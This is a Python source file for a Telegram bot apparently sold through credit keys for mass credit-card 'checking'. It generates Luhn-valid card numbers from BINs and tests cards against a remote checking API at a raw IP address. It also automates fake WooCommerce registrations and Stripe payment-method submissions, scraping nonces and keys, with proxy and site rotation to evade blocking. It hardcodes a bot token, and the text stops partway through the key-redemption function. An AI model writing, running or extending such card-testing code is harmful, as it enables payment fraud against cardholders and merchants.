import asyncio
import random
import string
import json
import os
import requests
import time
import concurrent.futures
import importlib
import importlib.util
from datetime import datetime, timedelta
from concurrent.futures import ThreadPoolExecutor
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    ContextTypes,
    filters
)
from telegram.error import TimedOut, NetworkError, BadRequest

from sd import check_card_sync
from sc import check_card_sync_sc

import aiohttp
import uuid
from fake_useragent import UserAgent
from urllib.parse import urlparse

# ============================================
# IMPORT as.py SAFELY (as is reserved keyword)
# ============================================
AS_IMPORTED = False
as_process_card = None

try:
    spec = importlib.util.spec_from_file_location("as_module", os.path.join(os.path.dirname(os.path.abspath(__file__)), "as.py"))
    if spec and spec.loader:
        as_module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(as_module)
        as_process_card = as_module.process_stripe_card
        AS_IMPORTED = True
        print("✅ as.py loaded successfully")
except Exception as e:
    print(f"⚠️ as.py import failed: {e}")
    AS_IMPORTED = False

# ============================================
# BOT CONFIGURATION
# ============================================
BOT_TOKEN = "8614291540:AAGHLQz8AVDF8v6C-AjmRN3N7-MD1UTz9tE"
OWNER_ID = 6733600097
CHARGE_CHANNEL = "@cjay234"
FEEDBACK_CHANNEL = "@cjayhits"
BOT_BRAND = "𝙲𝙹𝙰𝚈"
DATA_FILE = "bot_data.json"

# Increased pool + concurrency cap for faster mass checks
thread_executor = ThreadPoolExecutor(max_workers=50)
MASS_CONCURRENCY = 1  # how many cards to check in parallel

CREDITS_PER_KEY = 10000
CREDIT_COST_PER_CHECK = 5
SC_CREDIT_COST = 5
SD_CREDIT_COST = 5
AS_CREDIT_COST = 5
REQUEST_DELAY = 0.5
KEY_EXPIRY_MINUTES = 30

# ============================================
# DATA STORAGE
# ============================================
keys_db = {}
user_credits = {}
user_proxies = {}
user_sites = {}
user_proxy_enabled = {}
announcement_text = ""

user_current_proxy = {}
user_proxy_index = {}
user_site_index = {}
user_states = {}
user_messages = {}
user_animation_tasks = {}
stop_flags = {}
live_stats = {}
user_info_cache = {}  # user_id -> {"username": str, "first_name": str}

AS_DEFAULT_SITE = ""

# ============================================
# ANIMATION
# ============================================
ANIMATION_FRAMES = [
    "▰▰▰▱▱", "▱▰▰▰▱", "▱▱▰▰▰",
    "▰▱▰▰▱", "▰▰▱▰▰", "▰▱▰▱▰",
]

# ============================================
# SHOPIFY CONFIG
# ============================================
SHOPIFY_API_URL = "http://108.165.12.183:8081/"
SHOPIFY_DEFAULT_URL = "https://anseladams.org"
SHOPIFY_PRICES = ["$1.29", "$1.49", "$1.99", "$2.49", "$2.99", "$3.49", "$3.99", "$4.49", "$4.99"]
SHOPIFY_MAX_RETRIES = 3
SHOPIFY_MAX_ROTATIONS = 10

PROXY_FAIL_INDICATORS = [
    "connection_error", "connection refused", "connection failed",
    "timeout", "timed out", "proxy error", "socks error",
    "connect_error", "network error", "unreachable",
    "cannot connect", "couldn't connect", "ssl error",
    "certificate error", "handshake failed", "eof occurred",
    "broken pipe", "connection reset", "connection aborted",
    "name resolution", "could not resolve", "no route to host",
    "socket error", "oserror", "proxyconnect"
]

VALID_CARD_RESPONSES = [
    "card_declined", "declined", "insufficient", "do not honor",
    "otp", "3ds", "3d secure", "verification", "otp_required",
    "approved", "success", "charged", "generic_error",
    "incorrect_cvc", "incorrect_number", "incorrect_zip",
    "expired_card", "processing_error", "card_type_not_supported",
    "invalid_expiry", "invalid_cvc", "rate_limit"
]

DEAD_SITE_INDICATORS = [
    "dead site", "no message", "offline", "unreachable",
    "connection refused", "connection timeout", "timeout",
    "could not resolve", "dns", "name resolution",
    "404", "403", "500", "502", "503", "504",
    "maintenance", "under construction", "unavailable",
    "failed to connect", "no response", "refused",
    "network error", "site is dead", "site dead",
    "unable to connect", "couldn't connect", "cannot connect",
    "ssl", "certificate", "handshake", "readerror",
    "local variable", "cannot access"
]

# ============================================
# USER INFO HELPERS
# ============================================
def cache_user_info(user):
    if not user:
        return
    user_info_cache[user.id] = {
        "username": user.username or "",
        "first_name": user.first_name or "",
    }

def get_user_display(user_id):
    """Returns a readable handle like '@username' or 'First (id)'"""
    info = user_info_cache.get(user_id, {})
    uname = info.get("username", "")
    fname = info.get("first_name", "")
    if uname:
        return f"@{uname}"
    if fname:
        return fname
    return f"User {user_id}"

# ============================================
# PROXY FUNCTIONS
# ============================================
def is_proxy_enabled(user_id):
    return user_proxy_enabled.get(user_id, False)

def toggle_proxy(user_id):
    current = is_proxy_enabled(user_id)
    user_proxy_enabled[user_id] = not current
    if not current and user_id in user_proxies and user_proxies[user_id]:
        user_current_proxy[user_id] = user_proxies[user_id][0]
    save_data()
    return not current

def get_proxy_status_text(user_id):
    return "ON" if is_proxy_enabled(user_id) else "OFF"

def get_proxy(user_id):
    if not is_proxy_enabled(user_id):
        return None
    if user_id not in user_proxies or not user_proxies[user_id]:
        return None
    if user_id not in user_current_proxy or user_current_proxy[user_id] is None:
        user_current_proxy[user_id] = user_proxies[user_id][0]
    return user_current_proxy[user_id]

def rotate_proxy(user_id):
    if user_id not in user_proxies or not user_proxies[user_id]:
        return
    current = user_current_proxy.get(user_id)
    proxy_list = user_proxies[user_id]
    if current and current in proxy_list:
        idx = proxy_list.index(current)
        user_current_proxy[user_id] = proxy_list[(idx + 1) % len(proxy_list)]
    else:
        user_current_proxy[user_id] = proxy_list[0]

def is_proxy_failure(result):
    if not result or not isinstance(result, dict):
        return True
    status = str(result.get("status", "")).upper()
    msg = str(result.get("msg", "")).lower()
    if status in ("APPROVED", "DECLINED", "3DS_REQUIRED", "CCN_LIVE", "CHARGE"):
        return False
    if status == "ERROR":
        for indicator in PROXY_FAIL_INDICATORS:
            if indicator in msg:
                return True
        card_keywords = ["card_declined", "declined", "insufficient", "do_not_honor",
                         "incorrect_cvc", "incorrect_number", "expired", "generic_error",
                         "your card", "card was", "card number", "cvc", "zip"]
        for kw in card_keywords:
            if kw in msg:
                return False
        return True
    return False

def format_proxy_for_request(proxy_string):
    if not proxy_string:
        return None
    parts = proxy_string.strip().split(":")
    if len(parts) == 2:
        return {"http": f"http://{parts[0]}:{parts[1]}", "https": f"http://{parts[0]}:{parts[1]}"}
    elif len(parts) == 4:
        return {"http": f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}",
                "https": f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"}
    return None

def format_proxy_for_aiohttp(proxy_string):
    if not proxy_string:
        return None
    parts = proxy_string.strip().split(":")
    if len(parts) == 2:
        return f"http://{parts[0]}:{parts[1]}"
    elif len(parts) == 4:
        return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    return None

# ============================================
# STATE MANAGEMENT
# ============================================
def get_user_state(user_id):
    return user_states.get(user_id, None)

def set_user_state(user_id, state_data):
    user_states[user_id] = state_data

def clear_user_state(user_id):
    user_states.pop(user_id, None)

def get_stop_flag(user_id, check_type="mass_as"):
    if user_id not in stop_flags:
        stop_flags[user_id] = {}
    return stop_flags[user_id].get(check_type, False)

def set_stop_flag(user_id, value=True, check_type="mass_as"):
    if user_id not in stop_flags:
        stop_flags[user_id] = {}
    stop_flags[user_id][check_type] = value

# ============================================
# LIVE STATS
# ============================================
def init_live_stats(user_id, gateway_type="as"):
    live_stats[user_id] = {
        "total": 0, "approved": 0, "declined": 0,
        "3ds": 0, "charge": 0,
        "current_card": "", "current_response": "",
        "gateway_type": gateway_type, "frame": 0
    }

def update_live_stats(user_id, card, response, status, gateway_type="as"):
    if user_id not in live_stats:
        init_live_stats(user_id, gateway_type)
    s = live_stats[user_id]
    s["total"] += 1
    s["current_card"] = card
    s["current_response"] = response
    s["frame"] = s.get("frame", 0) + 1
    s["gateway_type"] = gateway_type

    if status in ("APPROVED", "SUCCESS", "CHARGED"):
        s["approved"] += 1
    elif status in ("DECLINED",):
        s["declined"] += 1
    elif status in ("3DS_REQUIRED", "OTP_REQUIRED", "OTP"):
        s["3ds"] += 1

def get_live_stats(user_id):
    return live_stats.get(user_id, {
        "total": 0, "approved": 0, "declined": 0,
        "3ds": 0, "charge": 0,
        "current_card": "", "current_response": "",
        "gateway_type": "as", "frame": 0
    })

def create_live_keyboard(user_id, check_type):
    stats = get_live_stats(user_id)
    card_display = stats['current_card'][:30] + "..." if len(stats['current_card']) > 30 else stats['current_card']
    resp_display = stats['current_response'][:35] + "..." if len(stats['current_response']) > 35 else stats['current_response']
    keyboard = [
        [InlineKeyboardButton(f"📊 Total: {stats['total']}", callback_data="no_action")],
        [InlineKeyboardButton(f"💳 {card_display}", callback_data="no_action")],
        [InlineKeyboardButton(f"📩 {resp_display}", callback_data="no_action")],
    ]
    keyboard.append([
        InlineKeyboardButton(f"✅ {stats['approved']}", callback_data="no_action"),
        InlineKeyboardButton(f"❌ {stats['declined']}", callback_data="no_action"),
        InlineKeyboardButton(f"🛡️ {stats['3ds']}", callback_data="no_action")
    ])
    keyboard.append([InlineKeyboardButton("🛑 STOP", callback_data=f"stop_{check_type}")])
    return InlineKeyboardMarkup(keyboard)

# ============================================
# SITE ROTATION
# ============================================
def get_next_site(user_id):
    if user_id not in user_sites or not user_sites[user_id]:
        return SHOPIFY_DEFAULT_URL, 0
    if user_id not in user_site_index:
        user_site_index[user_id] = 0
    site_list = user_sites[user_id]
    current_idx = user_site_index[user_id]
    site = site_list[current_idx]
    user_site_index[user_id] = (current_idx + 1) % len(site_list)
    return site, current_idx + 1

# ============================================
# ANIMATION
# ============================================
async def run_live_animation(user_id, check_type):
    try:
        while not get_stop_flag(user_id, check_type):
            if user_id in live_stats:
                live_stats[user_id]["frame"] = live_stats[user_id].get("frame", 0) + 1
            await update_live_message(user_id, check_type)
            await asyncio.sleep(0.5)
    except asyncio.CancelledError:
        pass
    except Exception:
        pass

async def update_live_message(user_id, check_type):
    try:
        if user_id not in user_messages:
            return
        msg = user_messages[user_id]
        if msg is None:
            return
        stats = get_live_stats(user_id)
        frame = ANIMATION_FRAMES[stats.get("frame", 0) % len(ANIMATION_FRAMES)]
        gateway_names = {
            "mass_as": "Auto Stripe Gateway",
            "mass_shopify": "Shopify Gateway",
            "mass_sd": "SD $2 Charge",
            "mass_sc": "SC $1 Charge"
        }
        header = f"{frame} LIVE CHECKING - {gateway_names.get(check_type, 'Unknown')}"
        text = f"<b>{header}</b>\n━━━━━━━━━━━━━━━━━━"
        keyboard = create_live_keyboard(user_id, check_type)
        await safe_edit(msg, text, reply_markup=keyboard)
    except Exception:
        pass

# ============================================
# PERSISTENCE
# ============================================
def save_data():
    try:
        data = {
            "keys_db": {k: {
                "credits": v["credits"],
                "status": v["status"],
                "redeemed_by": v["redeemed_by"],
                "created_at": v["created_at"].isoformat() if isinstance(v["created_at"], datetime) else str(v["created_at"])
            } for k, v in keys_db.items()},
            "user_credits": {str(k): v for k, v in user_credits.items()},
            "user_proxies": {str(k): v for k, v in user_proxies.items()},
            "user_sites": {str(k): v for k, v in user_sites.items()},
            "user_proxy_enabled": {str(k): v for k, v in user_proxy_enabled.items()},
            "announcement_text": announcement_text,
            "as_site": AS_DEFAULT_SITE,
            "user_info_cache": {str(k): v for k, v in user_info_cache.items()},
        }
        with open(DATA_FILE, 'w') as f:
            json.dump(data, f, indent=2)
    except Exception as e:
        print(f"Error saving data: {e}")

def load_data():
    global keys_db, user_credits, user_proxies, user_sites, user_proxy_enabled, announcement_text, AS_DEFAULT_SITE, user_info_cache
    try:
        if os.path.exists(DATA_FILE):
            with open(DATA_FILE, 'r') as f:
                data = json.load(f)
            if "keys_db" in data:
                keys_db = {}
                for k, v in data["keys_db"].items():
                    created_at = v.get("created_at")
                    if created_at and isinstance(created_at, str):
                        try:
                            created_at = datetime.fromisoformat(created_at)
                        except:
                            created_at = datetime.now()
                    keys_db[k] = {
                        "credits": v["credits"],
                        "status": v["status"],
                        "redeemed_by": v["redeemed_by"],
                        "created_at": created_at or datetime.now()
                    }
            user_credits = {int(k): v for k, v in data.get("user_credits", {}).items()}
            user_proxies = {int(k): v for k, v in data.get("user_proxies", {}).items()}
            user_sites = {int(k): v for k, v in data.get("user_sites", {}).items()}
            user_proxy_enabled = {int(k): v for k, v in data.get("user_proxy_enabled", {}).items()}
            announcement_text = data.get("announcement_text", "")
            AS_DEFAULT_SITE = data.get("as_site", "")
            user_info_cache = {int(k): v for k, v in data.get("user_info_cache", {}).items()}
    except Exception as e:
        print(f"Error loading data: {e}")

# ============================================
# LUHN & CARD GENERATION
# ============================================
def luhn_checksum(card_number):
    def digits_of(n):
        return [int(d) for d in str(n)]
    digits = digits_of(card_number)
    odd_digits = digits[-1::-2]
    even_digits = digits[-2::-2]
    checksum = sum(odd_digits)
    for d in even_digits:
        checksum += sum(digits_of(d * 2))
    return checksum % 10

def is_luhn_valid(card_number):
    return luhn_checksum(card_number) == 0

def generate_luhn_valid_number(base):
    base_clean = ''
    for c in base.lower():
        if c.isdigit():
            base_clean += c
        elif c == 'x':
            base_clean += 'x'
    if len(base_clean) < 13:
        return None
    card_length = 16
    if base_clean.startswith('34') or base_clean.startswith('37'):
        card_length = 15
    while len(base_clean) < card_length:
        base_clean += 'x'
    base_clean = base_clean[:card_length]
    number = list(base_clean)
    for i in range(len(number) - 1):
        if number[i] == 'x':
            number[i] = str(random.randint(0, 9))
    partial = ''.join(number[:-1])
    checksum = luhn_checksum(int(partial + '0'))
    check_digit = (10 - checksum) % 10
    number[-1] = str(check_digit)
    return ''.join(number)

def generate_card_from_pattern(pattern):
    parts = pattern.split('|')
    if len(parts) < 3:
        return None
    cc_pattern = parts[0]
    mm_pattern = parts[1]
    yy_pattern = parts[2]
    cvv_pattern = parts[3] if len(parts) > 3 else None
    cc = generate_luhn_valid_number(cc_pattern)
    if not cc or not is_luhn_valid(cc):
        return None
    now_year = datetime.now().year % 100
    if 'x' in mm_pattern.lower():
        mm = f"{random.randint(1, 12):02d}"
    else:
        mm = mm_pattern.zfill(2)
    if 'x' in yy_pattern.lower():
        yy = f"{random.randint(max(now_year + 1, 26), 34):02d}"
    else:
        yy = yy_pattern.zfill(2)
        year_int = int(yy)
        if year_int <= now_year or year_int > 34:
            yy = f"{random.randint(max(now_year + 1, 26), 34):02d}"
    if cvv_pattern:
        cvv = ''.join(str(random.randint(0, 9)) if c.lower() == 'x' else c for c in cvv_pattern)
    else:
        cvv = ''.join(str(random.randint(0, 9)) for _ in range(4)) if cc.startswith('3') else ''.join(str(random.randint(0, 9)) for _ in range(3))
    return f"{cc}|{mm}|{yy}|{cvv}"

def generate_cards_from_bin(bin_input, count):
    bin_input = bin_input.strip()
    if '|' in bin_input:
        cards = []
        for _ in range(count):
            card = generate_card_from_pattern(bin_input)
            if card:
                cards.append(card)
        return cards
    else:
        bin_clean = ''.join(c for c in bin_input if c.isdigit())
        if len(bin_clean) < 6:
            return None
        card_length = 15 if bin_clean.startswith(('34', '37')) else 16
        cc_pattern = bin_clean + 'x' * (card_length - len(bin_clean))
        cvv_pattern = 'x' * (4 if bin_clean.startswith('3') else 3)
        now_year = datetime.now().year % 100
        cards = []
        for _ in range(count):
            mm = f"{random.randint(1, 12):02d}"
            yy = f"{random.randint(max(now_year + 1, 26), 34):02d}"
            card = generate_card_from_pattern(f"{cc_pattern}|{mm}|{yy}|{cvv_pattern}")
            if card:
                cards.append(card)
        return cards

# ============================================
# CARD PARSING
# ============================================
def parse_card_universal(card_line):
    try:
        parts = card_line.strip().split('|')
        if len(parts) < 4:
            return None
        cc = parts[0].strip().replace(' ', '')
        mm = parts[1].strip()
        yy = parts[2].strip()
        cvv = parts[3].strip()
        if not cc.isdigit() or len(cc) < 13 or len(cc) > 19:
            return None
        if not mm.isdigit() or len(mm) != 2:
            mm = mm.zfill(2)
        if not yy.isdigit():
            return None
        if len(yy) == 4:
            yy = yy[2:]
        if not cvv.isdigit():
            return None
        return {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv}
    except Exception:
        return None

# ============================================
# SHOPIFY GATEWAY - ACCURATE RESPONSE
# ============================================
def is_valid_card_response(result):
    if not result or not isinstance(result, dict):
        return False
    status = result.get("status", "").upper()
    msg = str(result.get("msg", "")).lower()
    if status in ("APPROVED", "DECLINED", "3DS_REQUIRED"):
        return True
    for indicator in VALID_CARD_RESPONSES:
        if indicator in msg:
            return True
    return False

def is_site_dead_response(result):
    if not result or not isinstance(result, dict):
        return True
    if is_valid_card_response(result):
        return False
    status = result.get("status", "").upper()
    msg = str(result.get("msg", "")).lower()
    for indicator in DEAD_SITE_INDICATORS:
        if indicator in msg:
            return True
    if status == "ERROR" and (not msg or len(msg.strip()) < 3):
        return True
    if status == "ERROR":
        card_error_keywords = ["card", "cvv", "cvc", "expiry", "expired", "decline",
                               "insufficient", "limit", "generic_error", "card_declined"]
        if not any(kw in msg for kw in card_error_keywords):
            return True
    return False

def get_accurate_shopify_response(result_data, raw_text=""):
    if not isinstance(result_data, dict):
        return {"status": "ERROR", "msg": "Invalid API response", "response": ""}

    status = result_data.get("status", "").upper()
    message = result_data.get("message", "")
    response = result_data.get("response", result_data.get("site_response", result_data.get("merchant_response", "")))
    price = result_data.get("price", None)

    response_lower = str(response).lower() if response else ""
    message_lower = str(message).lower() if message else ""

    if status in ("APPROVED", "SUCCESS", "CHARGED"):
        final_status = "APPROVED"
        if "succeeded" in response_lower:
            final_msg = "Your card has been approved"
        elif "charged" in response_lower:
            final_msg = "Payment succeeded"
        else:
            final_msg = message if message else "Your card has been approved"
    elif status in ("3DS", "OTP_REQUIRED", "3DS_REQUIRED", "REQUIRES_AUTHENTICATION"):
        final_status = "3DS_REQUIRED"
        if "3ds" in response_lower or "3d secure" in response_lower:
            final_msg = "3D Secure authentication required"
        elif "otp" in response_lower:
            final_msg = "OTP verification required"
        else:
            final_msg = message if message else "Authentication required"
    elif status == "DECLINED":
        final_status = "DECLINED"
        if "insufficient" in response_lower or "insufficient" in message_lower:
            final_msg = "Insufficient funds"
        elif "do not honor" in response_lower or "do_not_honor" in message_lower:
            final_msg = "Do not honor"
        elif "incorrect_cvc" in response_lower or "incorrect_cvv" in response_lower:
            final_msg = "Incorrect CVC"
        elif "incorrect_number" in response_lower or "invalid number" in response_lower:
            final_msg = "Incorrect card number"
        elif "expired" in response_lower:
            final_msg = "Expired card"
        elif "card_declined" in response_lower:
            final_msg = "Card declined"
        elif "generic_error" in response_lower:
            final_msg = "Generic decline"
        else:
            final_msg = message if message else response if response else "Card declined"
    else:
        final_status = "ERROR"
        final_msg = message if message else response if response else "Unknown error"

    return {
        "status": final_status,
        "msg": final_msg,
        "price": price,
        "response": response
    }

def run_check_shopify(card_data, shopify_url=None, proxy=None):
    try:
        cc = card_data["cc"]
        mm = card_data["mm"]
        yy = card_data["yy"]
        cvv = card_data["cvv"]
        yy_full = f"20{yy}" if len(yy) == 2 else yy
        card_str = f"{cc}|{mm}|{yy_full}|{cvv}"
        url = shopify_url if shopify_url else SHOPIFY_DEFAULT_URL
        params = {"cc": card_str, "url": url}
        if proxy:
            params["proxy"] = proxy
        start_time = time.time()
        proxies = format_proxy_for_request(proxy) if proxy else None
        response = requests.get(SHOPIFY_API_URL, params=params, timeout=30, proxies=proxies)
        elapsed = time.time() - start_time
        try:
            result_data = response.json()
        except:
            result_data = {"raw": response.text}

        accurate = get_accurate_shopify_response(result_data, str(result_data))
        final_price = f"${accurate['price']}" if accurate['price'] else random.choice(SHOPIFY_PRICES)

        return {
            "status": accurate["status"],
            "msg": accurate["msg"][:200],
            "time": round(elapsed, 2),
            "price": final_price,
            "site_url": url,
            "site_response": accurate["response"][:100] if accurate["response"] else ""
        }
    except requests.exceptions.Timeout:
        return {"status": "ERROR", "msg": "timeout", "time": 30, "price": None, "site_url": shopify_url, "site_response": ""}
    except requests.exceptions.ConnectionError:
        return {"status": "ERROR", "msg": "connection_failed", "time": 0, "price": None, "site_url": shopify_url, "site_response": ""}
    except Exception as e:
        return {"status": "ERROR", "msg": str(e)[:50], "time": 0, "price": None, "site_url": shopify_url, "site_response": ""}

def run_check_shopify_with_rotation(card_data, user_id):
    proxy = get_proxy(user_id)
    if user_id not in user_sites or not user_sites[user_id]:
        for retry in range(SHOPIFY_MAX_RETRIES):
            result = run_check_shopify(card_data, SHOPIFY_DEFAULT_URL, proxy)
            if not is_site_dead_response(result):
                return result, 0
            if is_proxy_failure(result) and is_proxy_enabled(user_id):
                rotate_proxy(user_id)
                proxy = get_proxy(user_id)
            time.sleep(REQUEST_DELAY)
        return {"status": "ERROR", "msg": "Default site not responding", "time": 0, "price": None, "site_response": ""}, 0

    sites_tried = set()
    total_rotations = 0
    while total_rotations < SHOPIFY_MAX_ROTATIONS:
        site_url, site_idx = get_next_site(user_id)
        if site_url in sites_tried and len(sites_tried) >= len(user_sites[user_id]):
            break
        for retry in range(SHOPIFY_MAX_RETRIES):
            proxy = get_proxy(user_id)
            result = run_check_shopify(card_data, site_url, proxy)
            if not is_site_dead_response(result):
                return result, site_idx
            if is_proxy_failure(result) and is_proxy_enabled(user_id):
                rotate_proxy(user_id)
            time.sleep(0.3)
        sites_tried.add(site_url)
        total_rotations += 1
    return {"status": "ERROR", "msg": "No working sites available", "time": 0, "price": None, "site_response": ""}, 0

# ============================================
# GATEWAY WRAPPERS
# ============================================
def run_check_sd(card_data, proxy=None):
    try:
        cc, mm, yy, cvv = card_data["cc"], card_data["mm"], card_data["yy"], card_data["cvv"]
        card_str = f"{cc}|{mm}|{yy}|{cvv}"
        result = check_card_sync(card_str, proxy)
        return result
    except Exception as e:
        return {"status": "ERROR", "msg": str(e)[:50], "time": 0, "bin_info": "-", "bank": "-", "country": "-"}

def run_check_sc(card_data, proxy=None):
    try:
        cc, mm, yy, cvv = card_data["cc"], card_data["mm"], card_data["yy"], card_data["cvv"]
        card_str = f"{cc}|{mm}|{yy}|{cvv}"
        result = check_card_sync_sc(card_str, proxy)
        return result
    except Exception as e:
        return {"status": "ERROR", "msg": str(e)[:50], "time": 0, "bin_info": "-", "bank": "-", "country": "-"}

# ============================================
# AUTO STRIPE GATEWAY (AS)
# ============================================
def get_as_site(user_id=None):
    global AS_DEFAULT_SITE
    return AS_DEFAULT_SITE

def set_as_site(site_url):
    global AS_DEFAULT_SITE
    AS_DEFAULT_SITE = site_url
    save_data()
    return True

def normalize_as_url(url):
    url = url.strip()
    if not url.startswith(('http://', 'https://')):
        url = 'https://' + url
    url = url.rstrip('/')
    if '/my-account' not in url.lower():
        url += '/my-account'
    if not url.endswith('/'):
        url += '/'
    return url

def generate_as_guid():
    return str(uuid.uuid4())

async def process_as_card_async(site_url, card_data, proxy_url=None):
    try:
        if AS_IMPORTED and as_process_card:
            as_card_data = {
                'number': card_data['cc'],
                'exp_month': card_data['mm'],
                'exp_year': card_data['yy'],
                'cvc': card_data['cvv']
            }
            is_approved, message = await as_process_card(site_url, as_card_data, proxy_url)

            if "3DS_REQUIRED:" in message:
                actual_msg = message.replace("3DS_REQUIRED:", "")
                return {"status": "3DS_REQUIRED", "msg": actual_msg, "time": 0}
            elif is_approved:
                return {"status": "APPROVED", "msg": message, "time": 0}
            else:
                return {"status": "DECLINED", "msg": message, "time": 0}
        else:
            return await _builtin_as_check(site_url, card_data, proxy_url)
    except Exception as e:
        return {"status": "ERROR", "msg": str(e)[:100], "time": 0}

async def _builtin_as_check(site_url, card_data, proxy_url=None):
    ua = UserAgent()
    try:
        timeout = aiohttp.ClientTimeout(total=70)
        connector = aiohttp.TCPConnector(ssl=False)

        async with aiohttp.ClientSession(timeout=timeout, connector=connector) as session:
            parsed = urlparse(site_url)
            domain = f"{parsed.scheme}://{parsed.netloc}"

            username = ''.join(random.choices(string.ascii_lowercase, k=random.randint(8, 12)))
            number = random.randint(100, 9999)
            domains = ['gmail.com', 'yahoo.com', 'outlook.com', 'protonmail.com']
            email = f"{username}{number}@{random.choice(domains)}"

            headers = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'user-agent': ua.random,
            }

            resp = await session.get(site_url, headers=headers, proxy=proxy_url)
            resp_text = await resp.text()

            register_nonce = None
            if 'woocommerce-register-nonce" value="' in resp_text:
                register_nonce = resp_text.split('woocommerce-register-nonce" value="')[1].split('"')[0]

            if register_nonce:
                register_data = {
                    'email': email,
                    'woocommerce-register-nonce': register_nonce,
                    '_wp_http_referer': '/my-account/',
                    'register': 'Register',
                }
                await session.post(site_url, headers=headers, data=register_data, proxy=proxy_url)

            add_payment_url = f"{domain}/my-account/add-payment-method/"
            headers = {'user-agent': ua.random}
            resp = await session.get(add_payment_url, headers=headers, proxy=proxy_url)
            payment_page_text = await resp.text()

            add_card_nonce = None
            if 'createAndConfirmSetupIntentNonce":"' in payment_page_text:
                add_card_nonce = payment_page_text.split('createAndConfirmSetupIntentNonce":"')[1].split('"')[0]
            elif 'add_card_nonce":"' in payment_page_text:
                add_card_nonce = payment_page_text.split('add_card_nonce":"')[1].split('"')[0]

            stripe_key = None
            if '"key":"pk_' in payment_page_text:
                stripe_key = 'pk_' + payment_page_text.split('"key":"pk_')[1].split('"')[0]
            elif 'data-key="pk_' in payment_page_text:
                stripe_key = 'pk_' + payment_page_text.split('data-key="pk_')[1].split('"')[0]

            if not stripe_key:
                import re
                pk_match = re.search(r'pk_live_[a-zA-Z0-9]{24,}', payment_page_text)
                if pk_match:
                    stripe_key = pk_match.group(0)

            if not stripe_key:
                stripe_key = 'pk_live_VkUTgutos6iSUgA9ju6LyT7f00xxE5JjCv'

            stripe_headers = {
                'accept': 'application/json',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://js.stripe.com',
                'referer': 'https://js.stripe.com/',
                'user-agent': ua.random
            }

            stripe_data = {
                'type': 'card',
                'card[number]': card_data['cc'],
                'card[cvc]': card_data['cvv'],
                'card[exp_month]': card_data['mm'],
                'card[exp_year]': card_data['yy'],
                'allow_redisplay': 'unspecified',
                'billing_details[address][country]': 'AU',
                'guid': generate_as_guid(),
                'muid': generate_as_guid(),
                'sid': generate_as_guid(),
                'key': stripe_key,
            }

            pm_resp = await session.post('https://api.stripe.com/v1/payment_methods', headers=stripe_headers, data=stripe_data, proxy=proxy_url)
            pm_json = await pm_resp.json()

            if 'error' in pm_json:
                error_msg = pm_json['error'].get('message', 'Unknown error')
                if '3d' in error_msg.lower() or 'authentication' in error_msg.lower():
                    return {"status": "3DS_REQUIRED", "msg": error_msg, "time": 0}
                return {"status": "DECLINED", "msg": error_msg, "time": 0}

            pm_id = pm_json.get('id')
            if not pm_id:
                return {"status": "ERROR", "msg": "Failed to create Payment Method", "time": 0}

            confirm_headers = {
                'accept': 'application/json, text/javascript, */*; q=0.01',
                'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'origin': domain,
                'x-requested-with': 'XMLHttpRequest',
                'user-agent': ua.random
            }

            endpoints = [
                {'url': f"{domain}/?wc-ajax=wc_stripe_create_and_confirm_setup_intent", 'data': {'wc-stripe-payment-method': pm_id}},
                {'url': f"{domain}/wp-admin/admin-ajax.php", 'data': {'action': 'wc_stripe_create_and_confirm_setup_intent', 'wc-stripe-payment-method': pm_id}},
            ]

            for endp in endpoints:
                if not add_card_nonce:
                    continue
                endp['data']['_ajax_nonce'] = add_card_nonce
                endp['data']['wc-stripe-payment-type'] = 'card'

                try:
                    res = await session.post(endp['url'], data=endp['data'], headers=confirm_headers, proxy=proxy_url)
                    text = await res.text()

                    if 'success' in text:
                        js = json.loads(text)
                        if js.get('success'):
                            status = js.get('data', {}).get('status')
                            if status == 'succeeded':
                                return {"status": "APPROVED", "msg": "Your card has been approved", "time": 0}
                            elif 'requires' in str(status).lower():
                                return {"status": "3DS_REQUIRED", "msg": "Authentication required", "time": 0}
                            return {"status": "APPROVED", "msg": f"Card authenticated - Status: {status}", "time": 0}
                        else:
                            error_msg = js.get('data', {}).get('error', {}).get('message', 'Declined')
                            if 'otp' in error_msg.lower() or '3ds' in error_msg.lower() or 'verification' in error_msg.lower():
                                return {"status": "3DS_REQUIRED", "msg": error_msg, "time": 0}
                            return {"status": "DECLINED", "msg": error_msg, "time": 0}
                except:
                    continue

            return {"status": "ERROR", "msg": "Failed to confirm payment method", "time": 0}

    except asyncio.TimeoutError:
        return {"status": "ERROR", "msg": "Request timeout", "time": 0}
    except Exception as e:
        return {"status": "ERROR", "msg": str(e)[:100], "time": 0}

async def run_check_as_async(card_data, site_url, proxy=None):
    try:
        proxy_aiohttp = format_proxy_for_aiohttp(proxy)
        result = await process_as_card_async(site_url, card_data, proxy_aiohttp)
        return result
    except Exception as e:
        return {"status": "ERROR", "msg": str(e)[:100], "time": 0}

# ============================================
# KEY MANAGEMENT
# ============================================
def generate_key_code():
    part1 = "CJAY"
    part2 = ''.join(random.choices(string.ascii_uppercase + string.digits, k=4))
    part3 = ''.join(random.choices(string.ascii_uppercase + string.digits, k=4))
    part4 = ''.join(random.choices(string.digits, k=4))
    return f"{part1}-{part2}-{part3}-{part4}"

def create_key():
    key_code = generate_key_code()
    keys_db[key_code] = {
        "credits": CREDITS_PER_KEY,
        "status": "active",
        "redeemed_by": None,
        "created_at": datetime.now()
    }
    save_data()
    return key_code

def is_key_expired(key_info):
    created = key_info.get("created_at")
    if not created:
        return True
    if isinstance(created, str):
        try:
            created = datetime.fromisoformat(created)
        except:
            return True
    if datetime.now() - created > timedelta(minutes=KEY_EXPIRY_MINUTES):
        return True
    return False

def redeem_key(key_code, user_id):
    key_code = key_code.strip().upper()
    if key_code not in keys_db:
        return False, "Invalid key! Please check and try again.", None
    key_info = keys_db[key_code]
    if key_info["status"] != "active":
        return False, "This key has already been used or revoked!", None
    if key_info["redeemed_by"] is not None:
        return False, "This key is already redeemed by another user!", None
    if is_key_expired(key_info):
        key_info["status"] = "expired"
        save_data()
